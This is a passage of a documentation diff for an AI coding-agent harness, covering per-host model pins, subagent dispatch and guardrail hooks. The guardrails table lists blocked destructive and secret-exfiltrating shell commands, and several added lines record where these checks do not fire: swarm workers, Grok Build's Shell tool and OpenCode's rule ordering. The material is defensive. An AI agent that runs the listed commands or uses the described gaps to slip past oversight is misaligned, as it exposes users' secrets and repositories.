 | Workflows = skills, invoked `$bkit-design` | no project-scoped command surface: custom prompts are `~/.codex/prompts` only, not repo-shared, deprecated for skills (upstream declined repo-scoped prompts). bkit renders `.agents/skills/bkit-<workflow>/SKILL.md`, on Codex's skill path (`$REPO_ROOT/.agents/skills`), appending `(Codex)` to each skill's description, opening the body with a redirect banner pointing Antigravity sessions to `.agents/plugins/bkit/skills/bkit-<workflow>/SKILL.md`, and rewriting subagent invocations to `spawn_agent` with `fork_turns: "none"` (§ Subagent invocation). This path is Codex's; Antigravity ships its own skills in a plugin (`.agents/plugins/bkit/skills/`). |
 | `tools:` not enforced | No per-agent tool allowlist upstream. `sandbox_mode` cannot substitute, because every bkit agent is write-capable, so all would be `workspace-write`. Each agent gets the full built-in tool set regardless of declared `tools:`. GateGuard still gates, as everywhere. |
 
-> **GateGuard needs the `.codex/` layer trusted.** Codex loads project-local hooks only once that layer is trusted. Until then the hook is installed but never fires, so its presence proves nothing. The same holds for `bkit-guardrails.cjs`.
+> **GateGuard needs the `.codex/` layer trusted.** Codex loads project-local hooks only once that layer is trusted. Until then the hook is installed but never fires, so its presence proves nothing. The same holds for `bkit-guardrails.cjs`. On CLI 0.179.0 trust takes two prompts, folder trust and then `Review 7 hooks`, stored in `~/.codex/config.toml` as `[projects."<repo>"].trust_level` and one `trusted_hash` per hook.
 >
 > **Codex hooks cannot prompt.** Codex parses a hook's `permissionDecision: "ask"` but does not implement it: an ask is recorded as an error, and the call proceeds, so `bkit-guardrails.cjs` blocks the hard-deny tier for real and refuses the refused-once tier once: the first call of a recoverable command (a main-checkout `git reset`, `git stash push`, a branch switch) is denied with the advice as the reason, and the identical retry in the same session runs and is logged privately (§ Guardrails). The hook has no prompt, so the production tier (`main`, release tags, `gh release create` / `gh release delete`, `gh pr merge`) is a hard deny on every call: the agent asks the human to run it in their own terminal. `.bkit/core/engine/install/modules/index.integration.test.ts` asserts this. Codex's own rules files can prompt: a `prefix_rule` in `.codex/rules/*.rules` takes `decision = "allow"`, `"prompt"` or `"forbidden"`. Rules are experimental and load only once the `.codex/` layer is trusted. bkit writes `.codex/rules/bkit.rules`, which holds only the hard-deny shell rows as `decision = "forbidden"` prefix rules, so Codex refuses them even when the hook is missing; like the hooks, the file loads only once the layer is trusted (§ Permissions / auto-approve, `Shell / destructive` row).
 
@@ -94,7 +94,7 @@ network.enabled = true
 | --- | --- |
 | Install layout | the whole host is a workspace plugin at `.agents/plugins/bkit/` (`plugin.json` + `skills/` + `agents/` + `hooks.json` + `hooks/`) — Antigravity's own packaging surface, activated per project. `.agents/` root stays the dedicated Codex install. Optional `"$schema"` in `plugin.json` and `"statusMessage"` on hook entries in `hooks.json` are ignored by Antigravity and kept harmlessly. |
 | Workflows = skills at `.agents/plugins/bkit/skills/bkit-<workflow>/SKILL.md` | Antigravity auto-discovers a workspace plugin's `skills/`, and each plugin skill appends `(Antigravity)` to its description. Codex's workflow skills stay at `.agents/skills/bkit-*/` with `(Codex)` descriptions and a top-of-file redirect banner pointing Antigravity sessions to `.agents/plugins/bkit/skills/`; with both hosts installed Antigravity's selector lists both sets (accepted; `antigravity-codex-skill-overlap` advisory names which to pick). |
-| Prompt files + native `invoke_subagent` / `swarm` | prompts at `.agents/plugins/bkit/agents/*.md` — frontmatter `name`/`description`, model pin from § Models `Google` column (defaulting all 40 roles to `gemini-4-neon`, with `gemini-4-carbon` and `gemini-4-hydrogen` available via `google` overrides), `effort` from § Effort `Antigravity` column (clamped to each model's top rung), `tools:` respelled to Antigravity tool names. Antigravity custom-agent frontmatter accepts only model tiers (`inherit\|flash_lite\|flash\|pro`), rejects specific model IDs (`gemini-4-*`), and defaults to read-only when `tools:` is omitted; furthermore `Model: "pro"` resolves to `gemini-4-hydrogen-tiered-xhigh` (a downgrade from Carbon and Neon). `agy agents` therefore prints empty, while `.agents/plugins/bkit/agents/*.md` remain read-by-path role prompts. Workflow skills use one effective-pin delegation rule across fresh dispatches, retries and re-asks: resolve `model:` and `effort:` from `.agents/plugins/bkit/agents/<name>.md` with any explicit dispatch pin taking precedence; spawn privately via `invoke_subagent` (`TypeName: "self"`, `Workspace: "inherit"`, `Model: "inherit"`) only when the session matches both model and effort; otherwise spawn via the `swarm` tool (`action: "add"`, `model: "<model>-<effort>"`, `workspace: "inherit"`, repeating `<model>-<effort>` in the brief, then `kill` once reported), and if `swarm` is unavailable report which `<model>-<effort>` could not be started and leave the role pending instead of silently falling back. Each spawned subagent reads and follows its `.agents/plugins/bkit/agents/<name>.md` prompt file in a fresh conversation with no parent history, its own `conversationId`, and the active IDE or App 2.0 tool set plus MCP servers. `run_command` starts every call in a fresh shell (no persistent `cd`), so workflow skills rewrite the persistent-cwd note and instruct worktree commands to prefix `cd "{WORKTREE_PATH}" && ...`. |
+| Prompt files + native `invoke_subagent` / `swarm` | prompts at `.agents/plugins/bkit/agents/*.md` — frontmatter `name`/`description`, model pin from § Models `Google` column (defaulting all 40 roles to `gemini-4-neon`, with `gemini-4-carbon` and `gemini-4-hydrogen` available via `google` overrides), `effort` from § Effort `Antigravity` column (clamped to each model's top rung), `tools:` respelled to Antigravity tool names. Antigravity custom-agent frontmatter accepts only model tiers (`inherit\|flash_lite\|flash\|pro`), rejects specific model IDs (`gemini-4-*`), and defaults to read-only when `tools:` is omitted; furthermore `Model: "pro"` resolves to `gemini-4-hydrogen-tiered-xhigh` (a downgrade from Carbon and Neon). `agy agents` therefore prints empty, while `.agents/plugins/bkit/agents/*.md` remain read-by-path role prompts. Workflow skills use one effective-pin delegation rule across fresh dispatches, retries and re-asks: resolve `model:` and `effort:` from `.agents/plugins/bkit/agents/<name>.md` with any explicit dispatch pin taking precedence; spawn privately via `invoke_subagent` (`TypeName: "self"`, `Workspace: "inherit"`, `Model: "inherit"`) only when the session matches both model and effort; otherwise spawn via the `swarm` tool (`action: "add"`, `model: "<model>-<effort>"`, `workspace: "inherit"`, repeating `<model>-<effort>` in the brief, then `kill` once reported), and if `swarm` is unavailable report which `<model>-<effort>` could not be started and leave the role pending instead of silently falling back. Each spawned subagent reads and follows its `.agents/plugins/bkit/agents/<name>.md` prompt file in a fresh conversation with no parent history, its own `conversationId`, and the active IDE or App 2.0 tool set plus MCP servers. An `invoke_subagent` child runs every bkit hook. A `swarm` worker runs none: on App 2.41.3 it gets no `SessionStart` advisory and no `PreToolUse` guard, so its `git push --force` and `cat .env` run, and only Antigravity's own Permission Grants (`globalPermissionGrants.ask` / `deny`) stop it; their `ask` reaches the coordinator chat. `run_command` starts every call in a fresh shell (no persistent `cd`), so workflow skills rewrite the persistent-cwd note and instruct worktree commands to prefix `cd "{WORKTREE_PATH}" && ...`. |
 | Session + context telemetry | Antigravity 2.0 exports `ANTIGRAVITY_CONVERSATION_ID` and `ANTIGRAVITY_APP_DATA_DIR` (fallback `~/.gemini/antigravity`) to `run_command` subprocesses. `bkit workflows start` records the conversation's `antigravity` `session` fingerprint in `status.jsonl`, and `bkit workflows close` reads `PLANNER_RESPONSE` entries (`input_tokens + cache_read_tokens`, `created_at` in the run window) from `<appDataDir>/brain/<conversationId>/.system_generated/logs/transcript.jsonl` (plus any Antigravity conversation named in the run's `session` rows) into `outcome.context` (`host: "antigravity"`, `byAgent.orchestrator`). Subagent conversations linked to a chat by its spawner field in the `.db` roll up under that chat and are recorded per agent type in `byAgent`; a conversation known only by its transcript has no spawner link, stays its own entry and is not rolled up. |
 
 > **Antigravity tool names differ from Claude's (and across IDE/CLI vs App 2.0).** Prompt frontmatter (`applyAntigravityPrompt` / `antigravityToolsBlock` in `.bkit/core/engine/render/hosts.ts`) maps `Read`→`view_file`, `Write`→`write_to_file`, `Edit`→`replace_file_content`, `Bash`→`run_command`, `Grep`→`grep_search`, `Glob`→`list_dir`, `WebSearch`→`search_web`, `WebFetch`→`read_url`, and keeps `mcp__<server>__<tool>` unchanged. Antigravity App 2.0 names file tools `read_file` (`Path`, `StartLine`, `EndLine`, `ByteOffset`), `write_file` (`Path`) and `edit_file` (`Path`), while Antigravity IDE/CLI uses `view_file` (`AbsolutePath`), `write_to_file` (`TargetFile`), `replace_file_content` (`TargetFile`) and `multi_replace_file_content` (`TargetFile`); both use `run_command` (`CommandLine`).
@@ -196,7 +196,7 @@ The persistent variant is a `RunAtLoad` LaunchAgent plist (`~/Library/LaunchAgen
 | `name` | required | required | required | kebab-case, must match filename. Identical. |
 | `description` | required | required | required | Identical. |
 | `effort` | required (`low` / `medium` / `high` / `xhigh` / `max` — last two model-gated; Opus and Sonnet accept `xhigh`) | emitted from the Cursor column of the effort table in `prompts.md` § Frontmatter Conventions (`applyT3`) | emitted as a separate `variant:` field | `applyOpencodeAgent` reads the § Effort OpenCode column and writes it to `variant:`, not as a `#`-suffix on the model, because 1.x keeps the suffix in its model id and fails lookup. The OpenCode column ceilings out, so `medium` / `high` / `xhigh` / `max`→`max` and `low`→`none`, then `clampOpencodeVariant` clamps that to what the pinned model exposes on the gateway (`prompts.md` § Effort). The ollama gateway omits `variant:` entirely: its provider builds models with no variants, so any variant there is a hard 2.0 error. |
-| `tools` | required (e.g. `[Read, Grep, Glob, Write, Edit, Bash, WebFetch, WebSearch]`) | supported (allowlist) + `disallowedTools` denylist | object map `{ <tool>: true }` | Identity mapping on Cursor (verified), not enforced by Cursor CLI 2026.10.01 (measured: a `tools: [Read]` subagent keeps `Shell` / `Write` / every MCP tool). OpenCode: built-ins lowercased; `mcp__<server>__<tool>` respelled `<server>_<tool>` (`mcp__serena__*` → `serena_*`). |
+| `tools` | required (e.g. `[Read, Grep, Glob, Write, Edit, Bash, WebFetch, WebSearch]`) | supported (allowlist) + `disallowedTools` denylist | object map `{ <tool>: true }` | Identity mapping on Cursor (verified), not enforced by Cursor CLI 2026.10.01 (measured: a `tools: [Read]` subagent keeps `Shell` / `Write` / every MCP tool); not measured on Grok Build 2.0.25, which runs `.claude/agents/` instead (§ Cursor model catalog). OpenCode: built-ins lowercased; `mcp__<server>__<tool>` respelled `<server>_<tool>` (`mcp__serena__*` → `serena_*`). OpenCode 2.6.5 compiles `tools:` into allow rules placed after every `opencode.json` `ask` / `deny` row, and the last match wins, so a subagent's `bash` / `read` entries override those rows. |
 | `permissionMode` | required (`acceptEdits` standard) | not supported | not supported | Drop on Cursor and OpenCode. |
 | `maxTurns` | required | not supported | not supported | Drop on Cursor and OpenCode. |
 | `autoCompactWindow` | rendered from `bkit.autoCompactWindow` (default `300000`) on every `bkit-*` agent | not supported | not supported | Claude-only (omitted in prompt sources; rendered at install and upgrade from `package.json` `bkit.autoCompactWindow`, default `300000`). Other hosts: § Context compaction. |
@@ -215,29 +215,29 @@ Cursor model assignment: § Models below. It is a per-agent lookup, not derived
 
 ## Models
 
-> **Effort vs model — different mechanisms.** On Claude, `effort: low|medium|high|xhigh` sets the thinking budget on the pinned model. On Cursor, each agent has an explicit `model:`, and the agents use a diversity of native-pool models (`cursor-grok-4.5-high` / `composer-2.5`, with no API-pool defaults). The per-agent model assignment is canonical: derive Cursor's `model` from `prompts.md` § Models, not from `effort` alone.
+> **Effort vs model — different mechanisms.** On Claude, `effort: low|medium|high|xhigh` sets the thinking budget on the pinned model. On Cursor, each agent has an explicit `model:`, and the agents use a diversity of native-pool models (`grok-4.7-{effort}` / `composer-2.5`, with no API-pool defaults). Cursor ignores `effort:` when it resolves a subagent's model, so Grok cells carry the effort as an ID suffix (`grok-4.7-medium`, `-high`, `-xhigh`). The per-agent model assignment is canonical: derive Cursor's `model` from `prompts.md` § Models, not from `effort` alone.
 
 ### Cursor model catalog
 
 The pinned selections are canonical in `prompts.md` (§ Models `Cursor` column and § Orchestrators), not here. The Cursor set churns, so use the pull recipe below.
 
-> **Default install = first-party pool only.** The shipped Cursor pins are `cursor-grok-4.5-high` and `composer-2.5`, so workflows keep running when API credits are exhausted. API-pool models (Claude / GPT / Fable) are opt-in via `prompts.md` § Model Overrides, never default pins. To use Opus when you have API credits, paste the ready-to-use Opus override block in `prompts.md` § Model Overrides. It maps every Claude-opus-tier agent → `claude-opus-5-thinking-high`, and `/v0/models` has no Opus 5.5 ID. The Sonnet-tier override is `claude-sonnet-5-thinking-high` (Sonnet 5, not 5.5) or `gpt-5.6-sol-high`. Then run `bkit install --cursor`. The shipped sonnet cells stay on the first-party ceiling: `grok-4.5` lands 2.9 under the sonnet target at a quarter of Claude's cost per task. `cursor-grok-4.7` does not exist.
+> **Default install = first-party pool only.** The shipped Cursor pins are `grok-4.7-{effort}` and `composer-2.5`, so workflows keep running when API credits are exhausted. API-pool models (Claude / GPT / Fable) are opt-in via `prompts.md` § Model Overrides, never default pins. To use Opus when you have API credits, paste the ready-to-use Opus override block in `prompts.md` § Model Overrides. It maps every Claude-opus-tier agent → `claude-opus-5-5`. The Sonnet-tier override is `claude-sonnet-5-5` or `gpt-6.1-sol`. Then run `bkit install --cursor`. `grok-4.7` scores 45.3 on Long Agentic: 27.5 under the opus bar and 17.2 under the sonnet bar.
 
 Tier guidance:
 
 - **`composer-2.5`** ($) — default. Fast and cheap: build executors and utilities. First-party pool.
-- **`cursor-grok-4.5-high`** ($$) — default. Depth slots, synthesizers and parallel diversity (every orchestrator, the manager, and the agents that run `claude-opus-5-5` on Claude). First-party pool (Cursor and SpaceXAI), with Coding Agent Index parity with GPT-5.5 at a lower per-task cost. A `-fast` variant exists.
-- **`claude-opus-5-thinking-high`** ($$$) — override only. Deep review, audit and synthesis while API credits remain. `/v0/models` has Opus 5, not Opus 5.5 (`claude-opus-5-5` is the Claude pin). A `-fast` variant exists. It is on the API pool and burns credits, so pin it via § Model Overrides, never as a shipped default.
-- **`claude-sonnet-5-thinking-high`/`-xhigh`** ($$$) — override only. Sonnet 5 on the API pool. Not a shipped default. No Sonnet 5.5 ID exists.
-- **`gpt-5.*`** ($$$) — override only. An API-pool diversity hedge (`gpt-5.6-sol-high`, …). Not pinned.
-- **`claude-fable-5-thinking-high`/`-xhigh`** ($$$$) — override only. Cursor uses its own model IDs. For manual use in Claude Code, see `prompts.md` § Orchestrators.
+- **`grok-4.7`** ($$) — default. Depth slots, synthesizers and parallel diversity (every orchestrator, the manager, and the agents that run `claude-opus-5-5` on Claude). Orchestrators and the manager run `grok-4.7`, with the effort set at launch. First-party pool (Cursor and SpaceXSI), 45.3 on LiveBench Long Agentic, at the same price as `grok-4.5`. Agent files pin `grok-4.7-low` / `-medium` / `-high` / `-xhigh`, at standard speed. A plain `grok-4.7` resolves to `grok-4.7-high-fast`: high effort on the Fast tier, which bills $4/$12 per MTok against $2/$6 beyond the included pool. `-fast` IDs (`grok-4.7-xhigh-fast`, …) pin the Fast tier on purpose.
+- **`claude-opus-5-5`** ($$$) — override only. Deep review, audit and synthesis while API credits remain. It is on the API pool and burns credits, so pin it via § Model Overrides, never as a shipped default.
+- **`claude-sonnet-5-5`** ($$$) — override only. Sonnet 5.5 on the API pool. Not a shipped default.
+- **`gpt-6.*`** ($$$) — override only. An API-pool diversity hedge (`gpt-6.1-sol`, `gpt-6.2-sol`, …). Not pinned.
+- **`claude-fable-5-2`** ($$$$) — override only. For manual use in Claude Code, see `prompts.md` § Orchestrators.
 
-Cloud Agents API: `curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"`, with an agent-specific API key, because general keys can return HTTP 500 on `POST /v0/agents`. Verify before install, because Cursor models churn. The latest probe is in § Per-provider live model lookup.
+The Cursor CLI is Grok Build (`grok 2.0.25 [unified]`): `agent`, `cursor-agent` and `grok` are symlinks to `~/.grok/bin/agent-host`, which updates itself. Model IDs: `cursor-agent models`, after `cursor-agent login`. Verify before install, because Cursor models churn. The latest check is in § Per-provider live model lookup. The Cloud Agents API (`curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"`, with an agent-specific API key, because general keys can return HTTP 500 on `POST /v0/agents`) lists other names and is not the pin source.
 
 > [!NOTE]
-> **Native-default Cursor pins.** The defaults are first-party only (`cursor-grok-4.5-high` / `composer-2.5`), so the harness still runs with zero API credits. API-pool IDs remain in the live `/v0/models` catalog for manual override. One gap remains: the IDE subagent-runner != the Cloud Agents API, and per-subagent dispatch via `Task` has not been smoke-tested in practice. Confirm one dispatch per model ID before full validation.
+> **Native-default Cursor pins.** The defaults are first-party only (`grok-4.7-{effort}` / `composer-2.5`), so the harness still runs with zero API credits. API-pool IDs remain in the `cursor-agent models` list for manual override. Per-subagent dispatch via `Task` runs each agent on its pin (`cursor-agent` 2.0.21, 2026-12-20; Cursor IDE 3.35.11 runs the `.cursor/agents/` pin). Grok Build 2.0.25 loads none of the `.cursor/agents/` files: through its Claude compatibility layer, on by default, it runs `.claude/agents/*.md` with their Claude pins, and a repo without `.claude/agents/` gets no bkit subagents on the CLI. An ID Cursor does not know does not fail: the agent silently runs on the parent's model. Before shipping a new Cursor ID, confirm its resolution in the CLI log (`~/.grok/agent-host/daemon-logs/`, line "Resolved custom subagent model pins", `valid: true`).
 >
-> **Claude opus tier pins `claude-opus-5-5`.** The sonnet tier pins `claude-sonnet-5-5`. Both have a 1M context, at $4/$20 and $2/$10 per MTok. The haiku tier pins `claude-haiku-5-5`: 1M context, $0.10/$0.50 per MTok for prompts up to 100K tokens, and $0.50/$2.50 above. The targets are the 5.5 scores on the 2.0 board, `claude-opus-5-5` 72.8 and `claude-sonnet-5-5` 63.4, with no 5.0 bridging. Cursor's `/v0/models` catalog lists `claude-opus-5-thinking-high` / `-fast` and `claude-sonnet-5-thinking-high` / `-xhigh`, not the 5.5 IDs. The Cursor defaults stay on native models, under the native-only policy above.
+> **Claude opus tier pins `claude-opus-5-5`.** The sonnet tier pins `claude-sonnet-5-5`. Both have a 1M context, at $4/$20 and $2/$10 per MTok. The haiku tier pins `claude-haiku-5-5`: 1M context, $0.10/$0.50 per MTok for prompts up to 100K tokens, and $0.50/$2.50 above. The targets are the 5.5 scores on the 2.0 board, `claude-opus-5-5` 72.8 and `claude-sonnet-5-5` 62.5, with no 5.0 bridging. Cursor lists `claude-opus-5-5` and `claude-sonnet-5-5` on its API pool. The Cursor defaults stay on native models, under the native-only policy above.
 
 ### Per-subagent model assignment
 
@@ -309,20 +309,25 @@ Both hosts run a command as `/<filename-without-ext>` (`/bkit-build`, `/bkit-pla
 
 ## Guardrails
 
-Per-action gates on all five hosts, subagents included, enforced by each host's `bkit-guardrails` hook. Live runs prove the refused-once tier on Claude Code and OpenCode only; on Codex, Cursor and Antigravity it is not proven (live-check table below). This section is an overview only. The per-host encoding is in § Hooks and § Permissions / auto-approve.
+Per-action gates on all five hosts, subagents included, enforced by each host's `bkit-guardrails` hook. Live runs prove the refused-once tier on Claude Code, Codex, OpenCode and Antigravity, and on Cursor IDE only with the `sessionEnd` fix below (live-check table below). Two Cursor gaps leave the hook unloaded:
+
+- Cursor rejects the whole `.cursor/hooks.json` because it names the unknown `sessionStop` event, so Cursor IDE runs no `.cursor/hooks/` hook. In a repo that also installs Claude, the IDE runs the `.claude/settings.json` hooks instead: their `Bash` matcher misses the IDE's shell tool, so only read and edit calls are guarded there.
+- On Grok Build 2.0.25 (the Cursor CLI), `cat .env`, `sed -i`, network calls, pushes, `gh pr merge` and writes outside the repo pass every bkit guard: the `.claude/settings.json` matchers (`Bash|Read`) miss Grok's `Shell` tool, and Grok runs `.cursor/hooks.json` entries only with the user-level `cursor_hook_entries` feature, off by default.
+
+This section is an overview only. The per-host encoding is in § Hooks and § Permissions / auto-approve.
 
 <!-- prettier-ignore -->
 | Guard | Trigger | Effect | Enforcement |
 | --- | --- | --- | --- |
-| Destructive commands | Shell | deny: force-push (`--force-with-lease` included), `rm -rf` / `rm -fr` on `/`, `~`, `$HOME` or `${HOME}` (bare, `/`, `/*`; the hooks also catch `-Rf`, `-r -f`, `//` and `/.`), `chmod -R 777 /` (the hooks: any world-writable mode, `0777`, `a+rwx`, `o+w`); hard deny (every time, on every host): skipping git hooks (`--no-verify`, `git commit -n`, a `HUSKY=0` prefix on the git command, or `core.hooksPath` set through `git -c`, `--config-env=` or `git config`), any force push (`--force-with-lease` included), `sudo` / `doas`, package publish, `gh repo delete`, `rm -rf` on `/` or `~`, a private key or a `.env` file or its values sent off the machine, the value of a secret-named variable (`$NAME` or `${NAME}` where NAME ends in `_TOKEN`, `_KEY`, `_SECRET`, `_PASSWORD` or `_PAT`) sent by `curl` / `wget` to a host off the network allowlist or to a host the guard cannot read (`localhost`, `*.localhost` and `127.x.x.x` are this machine and keep the network tier), edits that weaken the guard or the manager, and a `git reset --hard`, `git clean`, whole-tree or file `git checkout` / `git restore`, forced `git checkout` / `git switch` or forced branch delete (`-D`, `-d -f`, `--delete --force`) that would lose work for good (decided by a `git status` check in the tree the command acts on, which `git -C`, `--work-tree` and the `git worktree remove` path name; an unknown state or target counts as at risk), and a shell write (numbered-descriptor redirects such as `2> file` included) to a ledger file or to a live hook or permission file (`.claude/settings.json`, `.claude/hooks/*`, `.codex/hooks.json`, `.codex/rules/*`, `.agents/plugins/*/hooks.json`), checked before the production and refused-once tiers, so such a write chained after one of those commands is a hard deny too; production: a push or merge to `main`, a remote-only push (`git push origin`), `HEAD`, `@`, wildcard or empty refspecs, `--follow-tags`, release tags, `gh release create` / `gh release delete`; refused once: recoverable changes (main-checkout branch switch, `git stash push`, plain `git reset`, `git restore` and `git clean`, `git rebase -i`, `git filter-branch`, other pushes, `brew install`, `gh pr close`, `bkit tests jump`); allowed: a feature-worktree cleanup with nothing to lose, `git stash list` / `show`, a code-free `bkit` `[skip ci]` commit | `classifyShell` in the `bkit-guardrails` hook on all five hosts (a plugin on OpenCode), on the parsed command: wrappers (`env -u FOO`, `timeout 30`, `nice -n 5`, `doas`, `setsid`, `busybox`) do not hide the program, and words only inside quotes are not refused. Hard deny → refused every time on all five. Refused once → the first call is denied with the reason, and the identical retry (host, working directory and command) by the same agent runs on all five: Claude Code keys the hold on the session id plus the agent id, Codex and Cursor on the session because their payloads carry no agent id, and Antigravity and OpenCode give each subagent its own conversation or session; each retry goes into the owner-only log `<git-common-dir>/bkit-outbox/guard/retries.jsonl` and the active bkit-manage run's `inbox.jsonl`, never into a tracked file (`bkit guard retries` rolls them up into one count-only `friction` row per rule). Production → an ask, only in a direct chat on a host that can show a prompt (Claude Code and Cursor: `ask`); the owner-answer ask (Owner answers row) is the other ask and fires in every mode; production is a hard deny inside a `/bkit-*` workflow, in a bkit-manage run, and on Codex, OpenCode and Antigravity. A consumer's own ask and deny rules live in the host's permission files (`.claude/settings.local.json`, `.codex/rules/*.rules`, repo-root `opencode.json`, `.cursor/cli.json`); `bkit upgrade` leaves them in place, and `bkit check` reports their ask rows as an advisory (bkit's own `--by=owner` rows in `.codex/rules/bkit.rules` and `.cursor/cli.json` are not reported). Install and upgrade also write the hard-deny rows that each host's rule syntax can state into that host's own deny list: `Bash(...)` globs in `.claude/settings.json`, `permission.bash` entries in `.opencode/opencode.json`, `prefix_rule` entries in `.codex/rules/bkit.rules` and `Shell(...)` entries in `.cursor/cli.json`, generated from `SHELL_DENY_TABLE` plus the always-denied `git stash drop` / `clear` row of `SHELL_TIER_TABLE`; the only ask rows they write are the owner-answer rows (Owner answers row); the hook covers the rest (§ Permissions / auto-approve, `Shell / destructive` row) |
-| Owner answers | Shell: `bkit decisions apply --by=owner` (or `--by owner`), with the program written as `bkit`, a path, `cli.js` or a shell variable the guard cannot read (`"$B"`, `"$(which bkit)"`) | Claude Code and Cursor: the hook asks on every call, in a direct chat, a workflow and a bkit-manage run. Codex, OpenCode and Antigravity: allowed outside a bkit-manage run, a hard deny inside one (the owner answers from a terminal) unless the verification record below gives the host `host rule` | Claude Code: hook plus eight generated `permissions.ask` rows (`Bash(*decisions apply --by=owner)` and the other shapes), which also match a path or `"$B"` program word. OpenCode: hook plus the same eight globs as `"ask"` in `permission.bash`, written before the deny globs so every deny glob wins under last-match order. Codex: hook plus two flag-first `prefix_rule` entries with `decision = "prompt"` in `.codex/rules/bkit.rules`; a prefix rule matches from the first word, so a path or `"$B"` call, or a flag after other flags, gets no Codex prompt. Cursor: hook only (no project-level ask rule is confirmed for `.cursor/cli.json`). Antigravity: hook only |
-| Secret files | Read tool; shell reads on all five hosts | Read tool: deny a private-key file (Claude and OpenCode: `*.pem` / `*.p12` / `id_rsa`; Antigravity and Cursor: the key files of § Permissions / auto-approve, shell row), refuse `.env` / `.env.*` once. Shell read (`shellSecretRead` in `classifyShell`): refused once on Claude, Antigravity, Cursor and OpenCode, and the identical retry runs; on every host a command that prints or sends a private key's content is denied on every call (hard deny, `privateKeyContentRead`; not verified on a real Codex host); an `.env` read, and a command that names a key file through a program that does not read it (`git rm`, `git add`, `git commit -m`), are refused once on every host, Codex included, and the identical retry runs; `ls` / `stat` / `rm` / `mv` naming a key file pass | No `Bash(...)` or `permission.bash` globs on Claude or OpenCode (§ Permissions / auto-approve); parsed shell secret reads go through `bkit-guardrails` on all five hosts |
-| Network | `curl` / `wget`, fetch tool | refused once unless host in allowlist (§ Network allowlist); a call that carries a secret-named variable is a hard deny instead (Destructive commands row) | Refused once on every host (`fetch` in `classifyShell`); the identical retry runs |
-| Shell-as-edit-channel | A known writer (`sed -i`, `tee`, `cp` / `mv`, `prettier --write`, … — § GateGuard), redirect into a source file; script runners stay silent; targets under the repo-root `tmp/` or in a system temp folder get nothing; any other path outside the repository keeps the advisory | Advisory: edit skips pre-edit gates | All five; OpenCode and Antigravity hold the first call once with the advisory, and the identical retry runs |
-| GateGuard | First edit per (session, agent, file); only a file under the repo-root `tmp/` or in a system temp folder gets no checklist; any other path outside the repository keeps it, and the edit tools still refuse its first write once | Investigation checklist; gate-config path → fix-code advisory; new file → reuse nudge; `docs/**.md` → density advisory | Advisory; `BKIT_GATEGUARD=deny` denies first touch once |
-| ReadGuard | Repeat read of an unchanged range | Use-earlier-output note | Advisory, never blocks |
-
-- **Fail-open at runtime, fail-closed unrendered:** a rendered hook that cannot read its payload allows the call, while unrendered guardrails templates in `.bkit/core/` check `typeof lexShell !== "function"` inside the managed block so direct execution or import fails closed instead of allowing commands. Cursor's `failClosed` on `bkit-guardrails.cjs` blocks when the hook process exits non-zero.
+| Destructive commands | Shell | deny: force-push (`--force-with-lease` included), `rm -rf` / `rm -fr` on `/`, `~`, `$HOME` or `${HOME}` (bare, `/`, `/*`; the hooks also catch `-Rf`, `-r -f`, `//` and `/.`), `chmod -R 777 /` (the hooks: any world-writable mode, `0777`, `a+rwx`, `o+w`); hard deny (every time, on every host): skipping git hooks (`--no-verify`, `git commit -n`, a `HUSKY=0` prefix on the git command, or `core.hooksPath` set through `git -c`, `--config-env=` or `git config`), any force push (`--force-with-lease` included), `sudo` / `doas`, package publish, `gh repo delete`, `rm -rf` on `/` or `~`, a private key or a `.env` file or its values sent off the machine, the value of a secret-named variable (`$NAME` or `${NAME}` where NAME ends in `_TOKEN`, `_KEY`, `_SECRET`, `_PASSWORD` or `_PAT`) sent by `curl` / `wget` to a host off the network allowlist or to a host the guard cannot read (`localhost`, `*.localhost` and `127.x.x.x` are this machine and keep the network tier), edits that weaken the guard or the manager, and a `git reset --hard`, `git clean`, whole-tree or file `git checkout` / `git restore`, forced `git checkout` / `git switch` or forced branch delete (`-D`, `-d -f`, `--delete --force`) that would lose work for good (decided by a `git status` check in the tree the command acts on, which `git -C`, `--work-tree` and the `git worktree remove` path name; an unknown state or target counts as at risk), and a shell write (numbered-descriptor redirects such as `2> file` included) to a ledger file or to a live hook or permission file (`.claude/settings.json`, `.claude/hooks/*`, `.codex/hooks.json`, `.codex/rules/*`, `.agents/plugins/*/hooks.json`), checked before the production and refused-once tiers, so such a write chained after one of those commands is a hard deny too; production: a push or merge to `main`, a remote-only push (`git push origin`), `HEAD`, `@`, wildcard or empty refspecs, `--follow-tags`, release tags, `gh release create` / `gh release delete`; refused once: recoverable changes (main-checkout branch switch, `git stash push`, plain `git reset`, `git restore` and `git clean`, `git rebase -i`, `git filter-branch`, other pushes, `brew install`, `gh pr close`, `bkit tests jump`); allowed: a feature-worktree cleanup with nothing to lose, `git stash list` / `show`, a code-free `bkit` `[skip ci]` commit | `classifyShell` in the `bkit-guardrails` hook on all five hosts (a plugin on OpenCode), on the parsed command: wrappers (`env -u FOO`, `timeout 30`, `nice -n 5`, `doas`, `setsid`, `busybox`) do not hide the program, and words only inside quotes are not refused. Hard deny → refused every time on all five. Refused once → the first call is denied with the reason, and the identical retry (host, working directory and command) by the same agent runs on all five: Claude Code keys the hold on the session id plus the agent id, Codex and Cursor on the session because their payloads carry no agent id, and Antigravity and OpenCode give each subagent its own conversation or session; each retry goes into the owner-only log `<git-common-dir>/bkit-outbox/guard/retries.jsonl` and the active bkit-manage run's `inbox.jsonl`, never into a tracked file (`bkit guard retries` rolls them up into one count-only `friction` row per rule). Production → an ask, only in a direct chat on a host that can show a prompt (Claude Code and Cursor IDE: `ask`; on Cursor IDE only once Cursor loads `.cursor/hooks.json`, § Guardrails gaps above); the owner-answer ask (Owner answers row) is the other ask and fires in a direct chat and a workflow, and in a bkit-manage run on Claude Code; production is a hard deny inside a `/bkit-*` workflow, in a bkit-manage run, and on Codex, OpenCode and Antigravity. A consumer's own ask and deny rules live in the host's permission files (`.claude/settings.local.json`, `.codex/rules/*.rules`, repo-root `opencode.json`, `.cursor/cli.json`, of which Grok Build reads only the `deny` rows and Cursor IDE nothing); `bkit upgrade` leaves them in place, and `bkit check` reports their ask rows as an advisory (bkit's own `--by=owner` rows in `.codex/rules/bkit.rules` and `.cursor/cli.json` are not reported). Install and upgrade also write the hard-deny rows that each host's rule syntax can state into that host's own deny list: `Bash(...)` globs in `.claude/settings.json`, `permission.bash` entries in `.opencode/opencode.json`, `prefix_rule` entries in `.codex/rules/bkit.rules` and `Shell(...)` entries in `.cursor/cli.json`, generated from `SHELL_DENY_TABLE` plus the always-denied `git stash drop` / `clear` row of 